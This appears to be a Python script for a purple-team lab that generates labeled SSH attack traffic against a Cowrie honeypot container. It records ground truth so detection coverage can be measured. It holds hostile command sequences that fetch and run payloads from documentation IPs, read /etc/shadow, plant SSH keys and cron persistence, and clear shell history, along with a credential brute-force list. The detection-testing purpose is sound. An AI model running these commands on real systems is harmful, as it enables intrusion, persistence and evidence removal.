#!/usr/bin/env python3
"""
Labeled attack-traffic generator for the Honeypot Purple Team Lab.
Targets ONLY the Cowrie container on the internal Docker network.
Writes ground_truth.json so detection coverage can be measured honestly.
"""
import argparse, ipaddress, json, random, socket, time
from datetime import datetime, timezone
import paramiko

TARGET, PORT = "cowrie", 2222
GOOD_PASSWORD = "Summer2024!"          # accepted by userdb.txt (root:x:*)

# Documentation-only IPs (RFC 5737). The network is internal, so nothing is fetched.
SCENARIOS = {
    "system_discovery": {"technique": "T1082", "variants": [
        ["uname -a", "cat /proc/cpuinfo", "free -m"],
        ["lscpu", "uname -m", "df -h"],
        ["cat /etc/os-release", "uptime", "nproc"]]},
    "account_discovery": {"technique": "T1087.001", "variants": [
        ["whoami", "id", "cat /etc/passwd"],
        ["w", "last", "cat /etc/shadow"],
        ["who", "getent passwd", "cat /etc/group"]]},
    "ingress_tool_transfer": {"technique": "T1105", "variants": [
        ["cd /tmp", "wget http://198.51.100.23/bins/x86.sh", "chmod +x x86.sh", "./x86.sh"],
        ["cd /var/tmp", "curl -s -O http://203.0.113.7/miner.tar.gz", "tar xzf miner.tar.gz"],
        ["cd /tmp", "busybox tftp -g -r bot 192.0.2.44", "chmod 777 bot", "./bot"]]},
    "ssh_key_persistence": {"technique": "T1098.004", "variants": [
        ["mkdir -p ~/.ssh",
         "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7labkey attacker@lab' >> ~/.ssh/authorized_keys",
         "chmod 600 ~/.ssh/authorized_keys"],
        ["cd ~ && rm -rf .ssh && mkdir .ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILabKey lab' > .ssh/authorized_keys"]]},
    "cron_persistence": {"technique": "T1053.003", "variants": [
        ["(crontab -l 2>/dev/null; echo '*/5 * * * * /tmp/x86.sh') | crontab -"],
        ["echo '@reboot root /var/tmp/.update' >> /etc/crontab"]]},
    "indicator_removal": {"technique": "T1070.003", "variants": [
        ["unset HISTFILE", "history -c"],
        ["export HISTFILE=/dev/null", "rm -f ~/.bash_history"],
        ["ln -sf /dev/null ~/.bash_history", "history -c"]]},
    "benign_admin": {"technique": None, "variants": [
        ["ls -la", "pwd", "cd /var/www", "ls"],
        ["date", "ls /home", "echo hello"]]},
}

BRUTE_USERS = ["admin", "ubuntu", "test", "oracle", "pi"]
BRUTE_PASSWORDS = ["123456", "password", "admin", "root", "toor", "qwerty", "letmein", "1234"]
ROOT_DENIED = ["root", "123456", "password", "admin", "toor"]
BRUTE_COMBOS = [(u, p) for u in BRUTE_USERS for p in BRUTE_PASSWORDS] + [("root", p) for p in ROOT_DENIED]


def now():
    return datetime.now(timezone.utc).isoformat()


def safety_check():
    ip = ipaddress.ip_address(socket.gethostbyname(TARGET))
    if not ip.is_private:
        raise SystemExit(f"Refusing to run: {TARGET} resolved to non-private {ip}")
    return str(ip)


def connect(user, pw):
    sock = socket.create_connection((TARGET, PORT), timeout=10)
    src_port = sock.getsockname()[1]
    t = paramiko.Transport(sock)
    t.start_client(timeout=10)
    try:
        t.auth_password(user, pw)
    except paramiko.AuthenticationException:
        pass
    return t, src_port, t.is_authenticated()


def drain(chan):
    while chan.recv_ready():
        chan.recv(65535)


def run_shell(t, commands):
    chan = t.open_session()
    chan.get_pty()
    chan.invoke_shell()
    time.sleep(1.0); drain(chan)
    for c in commands:
        chan.send(c + "\n")
        time.sleep(random.uniform(0.8, 1.5)); drain(chan)
    chan.send("exit\n"); time.sleep(0.5)
    chan.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--rounds", type=int, default=3)
    ap.add_argument("--brute-attempts", type=int, default=20)
    ap.add_argument("--seed", type=int, default=42)
    ap.add_argument("--out", default="/scripts/ground_truth.json")
    a = ap.parse_args()
    random.seed(a.seed)
    target_ip = safety_check()
    truth = []

    for r in range(1, a.rounds + 1):
        for user, pw in random.sample(BRUTE_COMBOS, min(a.brute_attempts, len(BRUTE_COMBOS))):
            start = now()
            t, port, ok = connect(user, pw)
            t.close()
            truth.append({"round": r, "scenario": "brute_force", "technique": "T1110.001",
                          "src_port": port, "username": user, "password": pw,
                          "login_ok": ok, "commands": [], "start": start, "end": now()})
            time.sleep(0.3)

        order = list(SCENARIOS); random.shuffle(order)
        for name in order:
            s = SCENARIOS[name]
            cmds = s["variants"][(r - 1) % len(s["variants"])]
            start = now()
            t, port, ok = connect("root", GOOD_PASSWORD)
            if ok:
                run_shell(t, cmds)
            t.close()
            truth.append({"round": r, "scenario": name, "technique": s["technique"],
                          "src_port": port, "username": "root", "password": GOOD_PASSWORD,
                          "login_ok": ok, "commands": cmds, "start": start, "end": now()})
            time.sleep(1)

    with open(a.out, "w") as f:
        json.dump({"target": f"{TARGET} ({target_ip}):{PORT}", "generated": now(),
                   "connections": truth}, f, indent=2)

    print(f"Target: {TARGET} ({target_ip}):{PORT}")
    print(f"{'scenario':24} {'conns':>5} {'login_ok':>8}")
    for name in ["brute_force"] + list(SCENARIOS):
        rows = [x for x in truth if x["scenario"] == name]
        print(f"{name:24} {len(rows):>5} {sum(x['login_ok'] for x in rows):>8}")
    print(f"Ground truth written to {a.out}")


if __name__ == "__main__":
    main()
